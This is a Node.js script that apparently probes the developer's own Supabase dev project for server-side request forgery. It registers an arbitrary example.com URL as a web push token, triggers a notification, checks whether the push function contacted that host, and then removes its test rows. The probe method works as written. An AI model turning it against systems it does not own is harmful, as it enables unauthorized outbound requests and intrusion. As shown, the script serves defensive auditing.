// SECURITY PROBE (dev only): does register_push_token validate the endpoint,
// and will push-sender issue an outbound request to an arbitrary user-chosen
// URL? Registers an endpoint on a benign external host (example.com) with
// VALID recipient ECDH keys so encryption succeeds, triggers a self-addressed
// notification via the service role, and reads push_send_runs to see whether
// the deployed function connected to that host.
//
// Cleans up every row it creates. Run from repo root:
//   node <scratchpad>/ssrf-probe.mjs

import { readFileSync } from 'node:fs';
import { createECDH, randomBytes } from 'node:crypto';
import { createClient } from '@supabase/supabase-js';

const DEV_REF = 'iyajwrexifaeqqnkepvy';
const DEV_URL = `https://${DEV_REF}.supabase.co`;
const DEV_PUB = 'sb_publishable_rEN6iJin-cezdCfn705_8A_Z5iXShzT';

const env = {};
for (const line of readFileSync('.env.audit', 'utf8').split(/\r?\n/)) {
  const m = line.match(/^\s*([A-Z_0-9]+)\s*=\s*(.*?)\s*$/);
  if (m) env[m[1]] = m[2].replace(/^["']|["']$/g, '');
}

const b64url = (buf) => buf.toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const ecdh = createECDH('prime256v1');
ecdh.generateKeys();
const KEYS = { p256dh: b64url(ecdh.getPublicKey()), auth: b64url(randomBytes(16)) };

// Arbitrary attacker-chosen host. example.com is IANA-reserved and benign.
const SSRF_ENDPOINT = `https://example.com/trippy-ssrf-probe-${randomBytes(4).toString('hex')}`;

const admin = createClient(DEV_URL, env.SUPABASE_SERVICE_ROLE_DEV, { auth: { persistSession: false } });

async function signIn(n) {
  const c = createClient(DEV_URL, DEV_PUB, { auth: { persistSession: false } });
  const { data, error } = await c.auth.signInWithPassword({
    email: env[`DEV_USER_${n}_EMAIL`],
    password: env[`DEV_USER_${n}_PASSWORD`],
  });
  if (error) throw new Error(`sign-in ${n}: ${error.message}`);
  return { c, id: data.user.id, email: data.user.email };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const u1 = await signIn(1);
console.log(`signed in ${u1.email}`);
console.log(`registering arbitrary endpoint: ${SSRF_ENDPOINT}`);

let notifId = null;
try {
  // 1. Register an arbitrary non-push URL as this user's push token.
  const { error: regErr } = await u1.c.rpc('register_push_token', {
    p_platform: 'web',
    p_token: SSRF_ENDPOINT,
    p_keys: KEYS,
  });
  console.log(`register_push_token accepted arbitrary URL: ${!regErr}${regErr ? ' err=' + regErr.message : ''}`);

  // Confirm it was stored (proves no host/scheme validation).
  const { data: mine } = await u1.c.from('device_push_tokens').select('token, platform').eq('token', SSRF_ENDPOINT);
  console.log(`stored row: ${JSON.stringify(mine)}`);

  // 2. Trigger a self-addressed notification via the service role (clients
  //    cannot insert notifications). actor_id null => no block suppression.
  const { data: ins, error: insErr } = await admin
    .from('notifications')
    .insert({ recipient_id: u1.id, body: '[ssrf-probe] outbound-fetch check' })
    .select('id')
    .single();
  if (insErr) throw new Error(`notification insert: ${insErr.message}`);
  notifId = ins.id;
  console.log(`notification inserted id=${notifId}, webhook fires...`);

  // 3. Wait for pg_net + gateway + function.
  await sleep(8000);

  // 4. Read the run outcome (RLS zero-policies => service role only).
  const { data: runs } = await admin
    .from('push_send_runs')
    .select('outcome, tokens_attempted, delivered, pruned, detail')
    .eq('notification_id', notifId);
  console.log(`push_send_runs: ${JSON.stringify(runs, null, 2)}`);

  const run = (runs ?? [])[0];
  if (run) {
    const connected = run.delivered > 0 || (run.detail && /\d{3}/.test(run.detail)) || run.outcome === 'sent' || run.pruned > 0;
    console.log(
      connected
        ? '>>> SSRF CONFIRMED: the function issued an outbound request to the arbitrary host and saw an HTTP response.'
        : '>>> outbound attempt made but no HTTP response captured (detail above tells the story).',
    );
  } else {
    console.log('>>> no push_send_runs row — pipeline did not complete in the wait window.');
  }
} finally {
  // Cleanup.
  await u1.c.from('device_push_tokens').delete().eq('token', SSRF_ENDPOINT);
  if (notifId) {
    await admin.from('notifications').delete().eq('id', notifId);
    await admin.from('push_send_runs').delete().eq('notification_id', notifId);
  }
  await u1.c.auth.signOut();
  console.log('cleanup done');
}
